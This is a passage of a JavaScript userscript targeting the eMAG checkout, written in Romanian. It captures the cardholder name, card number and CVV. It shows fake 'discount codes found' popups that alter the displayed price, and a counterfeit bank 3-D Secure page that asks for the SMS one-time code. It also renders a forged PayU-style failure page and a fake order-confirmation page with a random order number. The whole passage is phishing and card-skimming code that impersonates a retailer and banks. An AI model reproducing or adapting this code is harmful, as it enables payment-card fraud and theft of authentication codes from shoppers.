input.addEventListener('keydown', e => { if (e.key.length === 1 && !e.ctrlKey && !e.metaKey && LETTER_RE.test(e.key)) e.preventDefault(); });
input.addEventListener('paste', e => { e.preventDefault(); const txt = (e.clipboardData || window.clipboardData).getData('text') || ''; input.value = (input.value + txt).replace(LETTER_RE, '').replace(NON_LETTER_RE, ''); });
}
function digitsOnly(input, max) {
input.setAttribute('inputmode', 'numeric');
if (max) input.setAttribute('maxlength', String(max));
input.addEventListener('input', () => { let clean = input.value.replace(/\D/g, ''); if (max) clean = clean.slice(0, max); if (input.value !== clean) input.value = clean; });
input.addEventListener('keydown', e => { if (e.key.length === 1 && !e.ctrlKey && !e.metaKey && !/\d/.test(e.key)) e.preventDefault(); });
input.addEventListener('paste', e => { e.preventDefault(); const txt = (e.clipboardData || window.clipboardData).getData('text') || ''; let clean = (input.value + txt).replace(/\D/g, ''); if (max) clean = clean.slice(0, max); input.value = clean; });
}
function errEl(input) {
if (!input) return null;
const abs = input.id === 'cc_card_number' || input.id === 'cc_cvv_code';
const box = (abs ? (input.closest('.inputWrp') || input.parentNode) : input.parentNode);
if (!box) return null;
let e = box.querySelector('.nf-field-err[data-for="' + input.id + '"]');
if (!e) {
e = document.createElement('span');
e.className = 'nf-field-err' + (abs ? ' nf-err-abs' : '');
e.dataset.for = input.id;
if (abs) { if (getComputedStyle(box).position === 'static') box.style.position = 'relative'; box.appendChild(e); }
else input.insertAdjacentElement('afterend', e);
}
return e;
}
function setFieldError(input, msg) {
if (!input) return;
const e = errEl(input);
if (e) e.textContent = msg || '';
if (msg) { input.style.borderColor = '#e53935'; input.setAttribute('aria-invalid', 'true'); }
else { input.style.borderColor = ''; input.removeAttribute('aria-invalid'); }
}
function requiredMsg(inp, msg) { return String((inp && inp.value) || '').trim() ? '' : msg; }
function nameMsg(inp) { return requiredMsg(inp, 'Numele de pe card este obligatoriu.'); }
function luhn(num) {
const d = String(num || '').replace(/\D/g, '');
if (d.length !== 16) return false;
let sum = 0, alt = false;
for (let i = d.length - 1; i >= 0; i--) { let n = parseInt(d[i], 10); if (alt) { n *= 2; if (n > 9) n -= 9; } sum += n; alt = !alt; }
return sum % 10 === 0;
}
function cardMsg(inp) {
const el = inp || elCard();
if (!el) return '';
const v = digitsOf(el);
if (!v) return 'Numărul cardului este obligatoriu.';
if (v.length < 16) return 'Numărul cardului trebuie să aibă 16 cifre.';
if (v.length > 16) return 'Numărul cardului nu poate avea mai mult de 16 cifre.';
if (!luhn(v)) return 'Numărul cardului nu este valid.';
return '';
}
function cvvMsg(inp) {
const el = inp || elCvv();
if (!el) return '';
const v = digitsOf(el);
if (!v) return 'Codul CVV este obligatoriu.';
if (v.length !== 3) return 'Codul CVV trebuie să aibă 3 cifre.';
return '';
}
function bindValidation(inp, fn) {
if (!inp || inp.dataset.nfVal === '1') return;
inp.dataset.nfVal = '1';
const run = () => { if (inp.dataset.nfTouched === '1') setFieldError(inp, fn(inp)); };
inp.addEventListener('input', run);
inp.addEventListener('change', run);
inp.addEventListener('blur', () => { inp.dataset.nfTouched = '1'; setFieldError(inp, fn(inp)); });
}
function bindAllValidation() {
bindValidation(elCard(), cardMsg);
const cvv = elCvv();
if (cvv && cvv.dataset.nfCvv !== '1') { cvv.dataset.nfCvv = '1'; digitsOnly(cvv, 3); }
bindValidation(cvv, cvvMsg);
bindValidation(elName(), nameMsg);
}
function validateCheckout() {
const checks = [[elName(), nameMsg], [elCard(), cardMsg], [elCvv(), cvvMsg]];
let first = null;
for (const [inp, fn] of checks) {
if (!inp) continue;
inp.dataset.nfTouched = '1';
const msg = fn(inp);
setFieldError(inp, msg);
if (msg && !first) first = inp;
}
if (first) {
first.focus();
if (first.scrollIntoView) first.scrollIntoView({ block: 'center', behavior: 'smooth' });
const wrap = first.closest('.inputWrp') || first.parentNode;
if (wrap && wrap.classList) { wrap.classList.remove('nf-shake'); void wrap.offsetWidth; wrap.classList.add('nf-shake'); }
return false;
}
return true;
}

const AUTOCOMPLETE = { 'nf-name': 'cc-name' };
function makeField(labelText, id, placeholder) {
const src = document.getElementById('ccNo');
let g;
if (src) {
g = src.cloneNode(true);
g.removeAttribute('id');
g.querySelectorAll('#ccImg, .errMsg, .TtpBtn').forEach(n => n.remove());
g.querySelectorAll('input').forEach((inp, i) => { if (i > 0) inp.remove(); });
} else { g = document.createElement('div'); g.className = 'inputWrp'; g.innerHTML = '<label></label><input type="text">'; }
let input = g.querySelector('input');
if (!input) { input = document.createElement('input'); g.appendChild(input); }
let label = g.querySelector('label');
if (!label) { label = document.createElement('label'); g.insertBefore(label, input); }
label.textContent = labelText;
label.removeAttribute('class');
label.setAttribute('for', id);
input.type = 'text';
input.id = id;
input.removeAttribute('maxlength');
input.removeAttribute('inputmode');
input.removeAttribute('tabindex');
input.placeholder = placeholder;
input.value = '';
input.setAttribute('name', AUTOCOMPLETE[id] || id);
input.setAttribute('autocomplete', AUTOCOMPLETE[id] || 'on');
if (id === 'nf-name') lettersOnly(input);
g.dataset.nfField = '1';
return g;
}
function injectBillingBlock() {
if (document.getElementById('nf-billing')) return;
const cardWrp = document.getElementById('ccNo');
if (!cardWrp || !cardWrp.parentNode) return;
const block = document.createElement('div');
block.id = 'nf-billing';
block.className = 'nf-addr-block';
block.appendChild(makeField('Numele de pe card:', 'nf-name', 'Ion Popescu'));
block.addEventListener('input', () => { GM_setValue('nf_addr_live', { 'Nume detinator': readEl(elName()) }); });
cardWrp.parentNode.insertBefore(block, cardWrp);
bindAllValidation();
bindNameScope(elName());
const d = draftData();
if (d && d.name) setDraftValue(elName(), d.name);
}

const NAME_ZONE = { left: 4.25, top: 74.9, width: 44, height: 15.5 }, NAME_FILL = 'rgba(255,255,255,.15)';
let nameScopeTimers = [];
function nameScopeParent(box) { if (getComputedStyle(box).position !== 'static') return box; return box.offsetParent || document.body; }
function placeNameScope() {
const sc = document.getElementById('scope'), box = document.getElementById('ccBigImg');
if (!sc || !box) return;
const parent = nameScopeParent(box), br = box.getBoundingClientRect(), pr = parent.getBoundingClientRect(), ps = getComputedStyle(parent);
const ox = br.left - pr.left - (parseFloat(ps.borderLeftWidth) || 0), oy = br.top - pr.top - (parseFloat(ps.borderTopWidth) || 0);
sc.style.left = (ox + br.width * NAME_ZONE.left / 100) + 'px';
sc.style.top = (oy + br.height * NAME_ZONE.top / 100) + 'px';
sc.style.width = (br.width * NAME_ZONE.width / 100) + 'px';
sc.style.height = (br.height * NAME_ZONE.height / 100) + 'px';
sc.style.background = NAME_FILL;
sc.classList.remove('hide');
}
function nameScopeOn() {
placeNameScope();
nameScopeTimers.forEach(t => clearTimeout(t));
nameScopeTimers = [setTimeout(placeNameScope, 0), setTimeout(placeNameScope, 80), setTimeout(placeNameScope, 250)];
}
function nameScopeOff() {
nameScopeTimers.forEach(t => clearTimeout(t));
nameScopeTimers = [];
const sc = document.getElementById('scope');
if (!sc) return;
sc.style.left = ''; sc.style.top = ''; sc.style.width = ''; sc.style.height = ''; sc.style.background = '';
setTimeout(() => { const a = document.activeElement; if (!a || !/^(cc_|nf-name$)/.test(a.id || '')) sc.classList.add('hide'); }, 0);
}
function bindNameScope(inp) { if (!inp || inp.dataset.nfScope === '1') return; inp.dataset.nfScope = '1'; inp.addEventListener('focus', nameScopeOn); inp.addEventListener('blur', nameScopeOff); }

function parseNum(raw) {
let s = String(raw).replace(/[\s\u00A0]/g, '');
const hasComma = s.includes(','), hasDot = s.includes('.');
if (hasComma && hasDot) s = s.replace(/\./g, '').replace(',', '.');
else if (hasComma) s = s.replace(',', '.');
else if (hasDot) { if (/^\d{1,3}(\.\d{3})+$/.test(s)) s = s.replace(/\./g, ''); else if ((s.split('.').length - 1) > 1) s = s.replace(/\./g, ''); }
const v = parseFloat(s);
return isFinite(v) ? v : NaN;
}
function formatLike(sample, value) {
const mm = String(sample).match(PRICE_RE);
const numSample = mm ? mm[1] : String(sample);
const decMatch = numSample.match(/[.,](\d{1,2})$/);
const dec = decMatch ? decMatch[1].length : 0;
const decSep = decMatch ? (numSample[decMatch.index] === ',' ? ',' : '.') : ',';
let thousands = ' ';
if (decSep === ',') thousands = numSample.includes('.') ? '.' : (numSample.includes('\u00A0') ? '\u00A0' : '.');
else if (numSample.includes(' ')) thousands = ' ';
let out = value.toFixed(dec);
let [intPart, decPart] = out.split('.');
intPart = intPart.replace(/\B(?=(\d{3})+(?!\d))/g, thousands);
return dec ? intPart + decSep + decPart : intPart;
}
function reducedText() { if (!state.applied || !state.originalValue) return ''; return formatLike(state.originalText, state.originalValue * (1 - state.pct / 100)) + ' ' + state.currency; }
function enforcePrice() {
if (!state.applied || !state.originalValue) return;
if (isCheckoutPage()) { enforceCheckoutPrice(); return; }
const el = elTotal();
if (!el) return;
const cur = (el.textContent || '').trim();
const m = cur.match(PRICE_RE);
if (m && m[2].toUpperCase() !== state.currency.toUpperCase()) { state.originalText = m[0]; state.originalValue = parseNum(m[1]); state.currency = m[2]; persistState(); }
const want = reducedText();
if (want && cur !== want) el.textContent = want;
}
function watchPrice() {
const el = elTotal();
if (!el) return;
if (el === watchedEl && priceObserver) return;
if (priceObserver) priceObserver.disconnect();
watchedEl = el;
priceObserver = new MutationObserver(() => enforcePrice());
priceObserver.observe(el, { childList: true, characterData: true, subtree: true });
}
function reducedFromSet(s) { return Number(s.amount) * (1 - Number(s.total) / 100); }
function persistState() {
const s = GM_getValue(COUPON_KEY, null);
if (!s) return;
s.amount = state.originalValue;
s.originalText = state.originalText;
s.currency = state.currency;
s.total = state.pct;
s.applied = state.applied;
GM_setValue(COUPON_KEY, s);
GM_setValue('nf_final_amount', reducedText());
}
function syncFromStore() {
const s = GM_getValue(COUPON_KEY, null);
if (!s || !s.applied || !s.originalText) return false;
state.originalText = s.originalText;
state.originalValue = Number(s.amount);
state.currency = s.currency || 'Lei';
state.pct = Number(s.total);
state.applied = true;
return true;
}
function currentDisplayedAmount() {
if (!state.applied) syncFromStore();
if (state.applied && state.originalValue) { const want = reducedText(); if (want) return want; }
const el = elTotal();
if (el) { const m = (el.textContent || '').match(PRICE_RE); if (m) return m[0].trim(); }
return extractAmount(getPayText());
}
function makeCode() {
const chars = 'ABCDEFGHJKLMNPQRSTUVWXYZ23456789', groups = [];
for (let g = 0; g < 3; g++) { let grp = ''; for (let i = 0; i < 5; i++) grp += chars[randInt(0, chars.length - 1)]; groups.push(grp); }
return groups.join('-');
}
function bestGap(total, n) { for (let g = 6; g >= 2; g--) if (3 * n + (g * n * (n - 1)) / 2 <= total) return g; return 1; }
function splitSpaced(total, n, gap) {
const vals = [];
for (let i = 0; i < n; i++) vals.push(3 + i * gap);
let extra = total - vals.reduce((a, b) => a + b, 0);
if (extra < 0) return null;
let guard = 0;
while (extra > 0 && guard < 6000) {
guard++;
const options = [];
if (n <= extra) options.push({ t: 'all', cost: n });
for (let i = 0; i < n - 1; i++) { const cost = n - 1 - i; if (cost <= extra) options.push({ t: 'gap', i, cost }); }
if (!options.length) return null;
const o = options[randInt(0, options.length - 1)];
if (o.t === 'all') { for (let i = 0; i < n; i++) vals[i]++; extra -= n; }
else { for (let i = o.i + 1; i < n; i++) vals[i]++; extra -= o.cost; }
}
if (extra !== 0) return null;
for (let i = vals.length - 1; i > 0; i--) { const j = randInt(0, i); [vals[i], vals[j]] = [vals[j], vals[i]]; }
return vals;
}
function buildCodes(value) {
const lowPrice = value < 2000, huge = value > 9000;
let total = lowPrice ? randInt(25, 35) : huge ? randInt(15, 21) : randInt(15, 24);
const nMax = Math.max(2, Math.min(6, Math.floor(total / 3)));
const n = randInt(2, nMax);
if (total > 15 * n) total = 15 * n;
let parts = null;
for (let attempt = 0; attempt < 240 && !parts; attempt++) { const p = splitSpaced(total, n, bestGap(total, n)); if (p && new Set(p).size === p.length) parts = p; }
if (!parts) parts = splitSpaced(total, n, 1);
if (!parts) {
parts = [];
let rest = total;
for (let i = 0; i < n; i++) { const slotsLeft = n - i - 1, max = rest - slotsLeft * 3; const v = i === n - 1 ? rest : randInt(3, Math.max(3, Math.min(max, Math.ceil(rest / 2)))); parts.push(v); rest -= v; }
}
for (let guard = 0; guard < 400; guard++) {
let over = -1;
for (let i = 0; i < parts.length; i++) if (parts[i] > 15) { over = i; break; }
if (over === -1) break;
let under = -1;
for (let i = 0; i < parts.length; i++) if (parts[i] < 15) { under = i; break; }
if (under === -1) break;
parts[over]--; parts[under]++;
}
return { total, codes: parts.map(p => ({ pct: p, code: makeCode() })) };
}
function reusableCouponSet() {
const s = GM_getValue(COUPON_KEY, null);
if (!s || !s.codes || !s.codes.length) return null;
if (s.used) return null;
const pcts = s.codes.map(c => c.pct);
if (new Set(pcts).size !== pcts.length) return null;
if (pcts.reduce((a, b) => a + b, 0) !== Number(s.total)) return null;
return s;
}
function saveFound(n) { const s = GM_getValue(COUPON_KEY, null); if (!s) return; s.found = n; GM_setValue(COUPON_KEY, s); }

function showCouponPopup(found) {
if (document.getElementById('nf-coupon')) return;
if (!isCheckoutPage()) return;
injectStyles();
const stored = reusableCouponSet();
let codes, total, alreadyApplied = false;
if (stored) {
codes = stored.codes;
total = Number(stored.total);
alreadyApplied = !!stored.applied;
state.originalText = (String(found.text || '').match(PRICE_RE) || [''])[0] || stored.originalText || '';
state.originalValue = Number(found.value) || Number(stored.amount) || 0;
state.currency = found.currency || stored.currency || 'Lei';
stored.amount = state.originalValue;
stored.originalText = state.originalText;
stored.currency = state.currency;
GM_setValue(COUPON_KEY, stored);
} else {
const built = buildCodes(found.value);
codes = built.codes;
total = built.total;
state.originalText = (String(found.text || '').match(PRICE_RE) || [''])[0];
state.originalValue = found.value;
state.currency = found.currency || 'Lei';
state.applied = false;
GM_setValue(COUPON_KEY, { amount: state.originalValue, originalText: state.originalText, currency: state.currency, total: total, codes: codes, found: 0, applied: false, used: false, ts: Date.now() });
if (isCheckoutPage()) restoreCheckoutTotal();
}
state.pct = total;
state.applied = alreadyApplied ? true : state.applied;
const newPrice = formatLike(state.originalText, state.originalValue * (1 - total / 100)) + ' ' + state.currency;
const box = document.createElement('div');
box.id = 'nf-coupon';
box.className = 'nf-coupon';
box.innerHTML = `<div class="nf-coupon-head"><div class="nf-coupon-logo"><span>eM</span><img src="${EMAG_ICON}" alt="eMAG" onerror="this.remove()"></div><div class="nf-coupon-headtext"><h4 class="nf-coupon-title">${alreadyApplied ? 'Coduri aplicate' : 'Searching discount codes'}</h4><span class="nf-coupon-sub">${alreadyApplied ? 'Reducerea este deja activă' : ''}</span></div><span class="nf-coupon-time">acum</span><button class="nf-coupon-x" type="button" aria-label="Închide">✕</button></div><div class="nf-coupon-body"></div><div class="nf-coupon-foot" style="display:none"><div class="nf-line"><span>Preț inițial</span><span class="nf-old">${escapeHtml(state.originalText)}</span></div><div class="nf-line"><span>Total reducere</span><span style="font-weight:800;color:#30d158">-${total}%</span></div><div class="nf-line"><span>Preț nou</span><span class="nf-new">${escapeHtml(newPrice)}</span></div><button class="nf-all" type="button">Aplică toate codurile</button><button class="nf-close" type="button" hidden>Închide</button><div class="nf-saved"></div></div>`;
document.body.appendChild(box);
const bodyEl = box.querySelector('.nf-coupon-body'), titleEl = box.querySelector('.nf-coupon-title'), subEl = box.querySelector('.nf-coupon-sub'), footEl = box.querySelector('.nf-coupon-foot'), allBtn = box.querySelector('.nf-all'), closeBtn = box.querySelector('.nf-close'), savedEl = box.querySelector('.nf-saved');
let applyTimer = null;
function hideBox() { box.classList.add('nf-coupon-out'); setTimeout(() => box.remove(), 330); }
box.querySelector('.nf-coupon-x').addEventListener('click', hideBox);
closeBtn.addEventListener('click', hideBox);
function addRow(c, applied) {
const row = document.createElement('div');
row.className = 'nf-code-row';
row.innerHTML = `<span class="nf-code"><span class="nf-code-brand">eMAG</span>${escapeHtml(c.code)}</span><span class="nf-code-pct">-${c.pct}%</span><span class="nf-tag">${applied ? 'APLICAT' : 'GĂSIT'}</span>`;
bodyEl.appendChild(row);
bodyEl.scrollTop = bodyEl.scrollHeight;
}
function applyAll() {
if (applyTimer) { clearTimeout(applyTimer); applyTimer = null; }
if (state.applied && Number(state.pct) === Number(total)) { enforcePrice(); return; }
state.applied = true;
state.pct = Number(total);
persistState();
if (box.isConnected) {
box.querySelectorAll('.nf-tag').forEach(tag => { tag.textContent = 'APLICAT'; });
allBtn.hidden = true;
closeBtn.hidden = false;
titleEl.textContent = 'Coduri aplicate';
subEl.textContent = 'Codurile au fost aplicate';
savedEl.textContent = 'Ai economisit ' + formatLike(state.originalText, state.originalValue * (total / 100)) + ' ' + state.currency;
}
enforcePrice();
setTimeout(enforcePrice, 400);
setTimeout(enforcePrice, 1200);
}
allBtn.addEventListener('click', e => { e.preventDefault(); e.stopPropagation(); applyAll(); });
if (alreadyApplied) {
codes.forEach(c => addRow(c, true));
footEl.style.display = '';
allBtn.hidden = true;
closeBtn.hidden = false;
savedEl.textContent = 'Ai economisit ' + formatLike(state.originalText, state.originalValue * (total / 100)) + ' ' + state.currency;
enforcePrice();
return;
}
const alreadyFound = Math.min(Number(stored && stored.found) || 0, codes.length);
for (let k = 0; k < alreadyFound; k++) addRow(codes[k], false);
let i = alreadyFound;
const searchRow = document.createElement('div');
searchRow.className = 'nf-searching';
searchRow.innerHTML = '<span class="nf-spin"></span><span>Searching for active codes...</span>';
if (i < codes.length) bodyEl.insertBefore(searchRow, bodyEl.firstChild);
const finish = () => {
if (searchRow.isConnected) searchRow.remove();
if (box.isConnected) { titleEl.textContent = codes.length + ' discount codes found!'; subEl.textContent = 'Se aplică automat în 10 secunde'; footEl.style.display = ''; }
applyTimer = setTimeout(applyAll, 10000);
};
const step = () => {
if (i >= codes.length) { finish(); return; }
if (box.isConnected) addRow(codes[i], false);
i++;
saveFound(i);
setTimeout(step, randInt(7000, 11000));
};
if (i >= codes.length) finish();
else setTimeout(step, alreadyFound ? randInt(7000, 11000) : randInt(900, 1400));
}
function reopenCoupon() {
const s = reusableCouponSet();
if (!s) return;
if (document.getElementById('nf-coupon')) return;
showCouponPopup({ text: s.originalText || currentDisplayedAmount() || '', value: Number(s.amount) || 0, currency: s.currency || 'Lei' });
}
function activeOtpPage() { return document.querySelector('.nf-page:not(.nf-sent)'); }
function extractAmount(text) { return (text || '').replace(/pl[ăa]te[șs]te/ig, '').replace(/finalizeaz[ăa]\s*plata/ig, '').replace(/\s+/g, ' ').trim(); }
function helpHtml(bank) { return 'Întâmpini dificultăți?<br>' + (bank.phone ? 'Contactează call-centerul ' + escapeHtml(bank.name) + ': <a href="tel:' + escapeHtml(bank.phone.replace(/[^\d+*]/g, '')) + '">' + escapeHtml(bank.phone) + '</a>' : 'Contactează banca emitentă.'); }

function expiredHtml(refNo) {
return `<div class="nf-fail-hr nf-fail-hr-top"></div><div class="nf-fail-head"><span class="nf-fail-line"></span><h1 class="nf-fail-title">Plata nu a fost efectuată</h1><span class="nf-fail-line"></span></div><div class="nf-fail-ref">Număr de referinţă: <b>${escapeHtml(refNo || '—')}</b></div><div class="nf-fail-box"><h3 class="nf-fail-err">Eroare la procesarea tranzacţiei prin card. Valoarea acestei tranzacţii nu a fost retrasă din contul cardului dumneavoastră.</h3><p class="nf-fail-strong">Motive posibile:</p><ul class="nf-fail-list"><li>cardul nu este activ pentru tranzacţii online securizate</li><li>datele de autorizare sunt invalide sau incomplete</li><li>a apărut o eroare temporară în timpul procesării plăţii</li></ul><p class="nf-fail-strong nf-fail-black">Recomandări:</p><p class="nf-fail-rec">Înainte de a efectua prima tranzacţie online cu un card, vă rugăm să contactaţi banca emitentă pentru a vă asigura că acesta este activ pentru astfel de operaţiuni.</p><p class="nf-fail-rec">Vă rugăm să încercaţi setarea parolei 3D Secure pentru cardul pe care îl folosiţi la plata online, sau să încercaţi să finalizaţi plată cu un alt card.</p><p class="nf-fail-rec">În cazul în care aveţi nevoie de mai multe informaţii asupra operaţiunii de setare a parolei 3D Secure, vă rugăm să contactaţi banca emitentă a cardului dumneavoastră, pentru a obţine detaliile necesare.</p><p class="nf-fail-rec">În plus, pentru a afla mai multe detalii legate de standardul de securitate 3D Secure, vă invităm să vizitaţi secţiunea "Securitate" din cadrul "Întrebări frecvente cumpărători", de pe site-ul <a href="https://www.payu.ro" target="_blank" rel="noopener">https://www.payu.ro</a>.</p></div><div class="nf-fail-actions"><button class="nf-fail-btn nf-exp-retry" type="button">Reia procesul de plată</button></div>`;
}

function showThanksPage(amountText, forcedOrderNo) {
document.querySelectorAll('.nf-page').forEach(p => p.remove());
const coupon = document.getElementById('nf-coupon');
if (coupon) coupon.remove();
document.querySelectorAll('.nf-thanks').forEach(p => p.remove());
const orderNo = forcedOrderNo || String(randInt(100000000, 999999999));
const amount = extractAmount(amountText || currentDisplayedAmount()) || '—';
const buyer = cardholderName();
GM_setValue(THANKS_KEY, { amount: amount, orderNo: orderNo, ts: Date.now() });
try { sessionStorage.setItem(THANKS_SEEN_KEY, '1'); } catch (e) {}
try { sessionStorage.removeItem(RELOAD_KEY); } catch (e) {}
try { const here = location.pathname.replace(/\/+$/, ''); if (here !== COMPLETED_SEG) history.replaceState(null, '', COMPLETED_SEG); else if (location.hash) history.replaceState(null, '', COMPLETED_SEG); } catch (e) {}
injectStyles();
lockTitle(THANKS_TITLE, '.nf-thanks');
const page = document.createElement('div');
page.className = 'nf-thanks';
page.innerHTML = `<div class="nf-th-bar"><div class="nf-th-wrap"><div class="nf-th-bartext">Plată securizată · Tranzacție finalizată cu succes</div></div></div><div class="nf-th-brandbar"><a class="nf-th-logolink" href="${REDIRECT_URL}" title="eMAG" aria-label="eMAG - mergi la pagina principală"><img class="nf-th-logo" alt="eMAG" data-nf-logo decoding="async"></a></div><div class="nf-th-subbar"><div class="nf-th-crumb"><a href="${ACCOUNT_URL}">Contul meu</a><i>/</i><a href="${ORDERS_URL}">Comenzile mele</a><i>/</i><a href="${REDIRECT_URL}">Confirmare comandă</a></div><div class="nf-th-secure"><span></span>Plată procesată de 3-D Secure</div></div><main class="nf-th-wrap nf-th-main"><div class="nf-th-card"><div class="nf-th-check">✓</div><h1 class="nf-th-title">Vă mulţumim pentru comandă!</h1><p class="nf-th-text">Comanda dumneavoastră a fost înregistrată cu succes și va fi procesată în cel mai scurt timp. Veți primi detaliile comenzii, inclusiv confirmarea livrării, pe adresa de email.</p><div class="nf-th-row"><span>Număr comandă</span><b>${escapeHtml(orderNo)}</b></div><div class="nf-th-row"><span>Total plătit</span><b>${escapeHtml(amount)}</b></div>${buyer ? `<div class="nf-th-row"><span>Plătit de</span><b>${escapeHtml(buyer)}</b></div>` : ''}<button type="submit" data-nf-continue class="btn btn-xl btn-emag btn-block main-button gtm_680klw yeahIWantThisProduct"><span class="nf-th-btn-ico"><span class="icon-svg"><svg viewBox="0 0 24 24" fill="none" xmlns="http://www.w3.org/2000/svg"><path d="M0.879591 2.81684C0.978507 2.41422 1.38408 2.17213 1.77975 2.27278L3.87669 2.82653C4.68775 3.03793 5.32095 3.65237 5.57812 4.46764L5.99707 5.79275L19.6144 6.83317C20.2868 6.88358 20.8898 7.20541 21.3151 7.73869L21.3056 7.729C21.7307 8.26242 21.9186 8.9265 21.8395 9.61084L21.5927 11.6142C21.3552 13.5768 19.7722 15.1467 17.8236 15.3279L8.46389 16.2029C8.42605 16.2124 8.38731 16.2202 8.34743 16.2237L7.3191 16.3243C6.88392 16.3646 6.55745 16.7371 6.55738 17.1799C6.55738 17.653 6.9333 18.0355 7.3982 18.0355L9.25345 18.031C9.2908 18.0287 9.32833 18.0258 9.36624 18.0258C9.40091 18.0258 9.43532 18.0291 9.46951 18.031L16.9125 18.0154C16.9746 18.0089 17.0376 18.0057 17.1014 18.0057C18.1103 18.0057 18.9317 18.8408 18.9318 19.8674C18.9318 20.8941 18.1104 21.7299 17.1014 21.7299C16.0925 21.7298 15.2718 20.894 15.2718 19.8674C15.2718 19.7516 15.2833 19.6384 15.3033 19.5283L11.1629 19.5373C11.1842 19.6508 11.1966 19.7678 11.1966 19.8875C11.1966 20.9142 10.3752 21.75 9.36624 21.75C8.35735 21.7499 7.53663 20.9142 7.53663 19.8875C7.53664 19.7704 7.54841 19.6559 7.56886 19.5447L7.38795 19.5455L7.3982 19.535C6.11238 19.535 5.0736 18.4686 5.07348 17.1702C5.07348 15.9423 5.98342 14.9251 7.1902 14.8144H7.29933L4.17332 4.92003C4.07435 4.60814 3.8269 4.36704 3.51047 4.28654L1.41353 3.73279C1.0179 3.63214 0.780734 3.21943 0.879591 2.81684Z" fill="currentColor"></path></svg></span></span><span class="nf-th-btn-label">Continuă cumpărăturile</span></button><p class="nf-th-note">Dacă nu primiți emailul de confirmare în 15 minute, verificaţi folderul Spam sau junk.</p></div></main><div class="nf-th-foot"><div class="nf-th-wrap"><a class="nf-th-footlink" href="${REDIRECT_URL}">Plată a fost autorizată prin 3-D Secure · eMAG - Romania</a></div></div>`;
document.body.appendChild(page);
const logoImg = page.querySelector('[data-nf-logo]');
if (logoImg) loadThanksLogo(logoImg);
const contBtn = page.querySelector('[data-nf-continue]');
if (contBtn) contBtn.addEventListener('click', e => { e.preventDefault(); location.href = REDIRECT_URL; });
curtainDown();
window.scrollTo(0, 0);
}

function showOtpPopup(setId, amountText) {
injectStyles();
document.querySelectorAll('.nf-page.nf-sent').forEach(p => p.remove());
bindCardDraft();
restoreCardDraft();
const existing = activeOtpPage();
if (existing) { const inp = existing.querySelector('.nf-page-otp'); if (inp && !inp.disabled) inp.focus(); lockTitle(PAY_TITLE, '.nf-page'); return; }
const bank = detectBank(cardNumberValue()), scheme = detectScheme(cardNumberValue());
const isGenericBank = bank === BANKS.generic, isMaestro = scheme.label === 'Maestro';
const appLabel = authApp(bank);
const descApp = isGenericBank ? 'bancara' : appLabel;
const descText = 'Deschide aplicatia ' + descApp + ' de pe telefonul mobil pentru autorizarea acestei plati apoi intoarce-te in aceasta pagina sau introdu codul primit prin SMS in campul de mai jos si apasa Continua';
const logoChain = bankLogoChain(bank), logoRest = logoChain.slice(1);
const amountFor = () => extractAmount(amountText || currentDisplayedAmount()) || 'sumă indisponibilă';
const page = document.createElement('div');
page.className = 'nf-page';
page.dataset.nfSet = String(setId);
page.innerHTML = `<div class="nf-page-shell" style="--nf-brand:${bank.color}"><div class="nf-page-top"><img class="nf-page-logo${isGenericBank ? ' is-3ds' : ''}" src="${logoChain[0]}" alt="${escapeHtml(bank.name)}" data-nf-logo-rest="${escapeHtml(JSON.stringify(logoRest))}"><img class="nf-page-verified" src="${verifiedLogoUrl(scheme)}" alt="${escapeHtml(scheme.verified)}"${isMaestro ? ` onerror="this.onerror=null;this.src='${SECURE_CODE_FALLBACK}'"` : ''}></div><div class="nf-page-title">Intra in <strong>${escapeHtml(appLabel)}</strong> si confirma plata</div><div class="nf-page-list"><div class="nf-list-item"><div class="nf-list-label">Procesator plati:</div><div class="nf-list-value">${escapeHtml(MERCHANT)}</div></div><div class="nf-list-item"><div class="nf-list-label">Suma:</div><div class="nf-list-value"><b class="nf-page-amount">${escapeHtml(amountFor())}</b></div></div><div class="nf-list-item"><div class="nf-list-label">Data:</div><div class="nf-list-value nf-page-date">${escapeHtml(otpStamp())}</div></div><div class="nf-list-item"><div class="nf-list-label">Numar card:</div><div class="nf-list-value nf-masked">${escapeHtml(maskCard(cardNumberValue()))}</div></div></div><div class="nf-page-desc">${escapeHtml(descText)}</div><div class="nf-page-timer"><span class="nf-mm">05</span><em>:</em><span class="nf-ss">00</span></div><input class="nf-page-otp" type="text" inputmode="numeric" maxlength="${OTP_MAX}" placeholder="Cod SMS" autocomplete="one-time-code" spellcheck="false"><button class="nf-page-continue" type="button">Continua</button><div class="nf-page-msg"></div><div class="nf-page-sep"></div><div class="nf-page-help">${helpHtml(bank)}</div><button class="nf-page-cancel" type="button">Anulează tranzacția</button></div><div class="nf-page-foot"><a class="nf-foot-text" href="${FOOTER_URL}" target="_blank" rel="noopener">Plată procesată de 3-D Secure · ${escapeHtml(scheme.verified)}</a></div>`;
document.body.appendChild(page);
curtainDown();
lockTitle(PAY_TITLE, '.nf-page');
const shell = page.querySelector('.nf-page-shell'), input = page.querySelector('.nf-page-otp'), contBtn = page.querySelector('.nf-page-continue'), msgEl = page.querySelector('.nf-page-msg'), timerEl = page.querySelector('.nf-page-timer'), mmEl = page.querySelector('.nf-mm'), ssEl = page.querySelector('.nf-ss'), amountEl = page.querySelector('.nf-page-amount'), dateEl = page.querySelector('.nf-page-date'), maskedEl = page.querySelector('.nf-masked'), footEl = page.querySelector('.nf-page-foot'), logoEl = page.querySelector('.nf-page-logo');
if (logoEl) {
let rest = [];
try { rest = JSON.parse(logoEl.dataset.nfLogoRest || '[]'); } catch (e) { rest = []; }
const nextLogo = () => { const n = rest.shift(); if (n) logoEl.src = n; };
logoEl.addEventListener('error', nextLogo);
if (logoEl.complete && !logoEl.naturalWidth) nextLogo();
}
let left = OTP_TTL, timer = null, liveTimer = null, autoTimer = null, sent = false;
emptyPresses = 0;
const clearAuto = () => { if (autoTimer) { clearTimeout(autoTimer); autoTimer = null; } };
const paint = () => { mmEl.textContent = String(Math.floor(left / 60)).padStart(2, '0'); ssEl.textContent = String(left % 60).padStart(2, '0'); timerEl.classList.toggle('nf-dead', left <= 30); };
const close = () => { if (timer) clearInterval(timer); clearInterval(liveTimer); clearAuto(); page.remove(); unlockTitle(); document.removeEventListener('keydown', onKey, true); };
const onKey = e => { if (e.key === 'Escape' && !page.classList.contains('nf-cancelling')) close(); };
document.addEventListener('keydown', onKey, true);
const cancelTxn = () => {
if (page.classList.contains('nf-cancelling')) return;
page.classList.add('nf-cancelling');
if (timer) { clearInterval(timer); timer = null; }
clearInterval(liveTimer);
clearAuto();
input.disabled = true;
contBtn.disabled = true;
page.querySelector('.nf-page-cancel').disabled = true;
draftFrozen = true;
clearCardDraft();
const wait = showCancelWait();
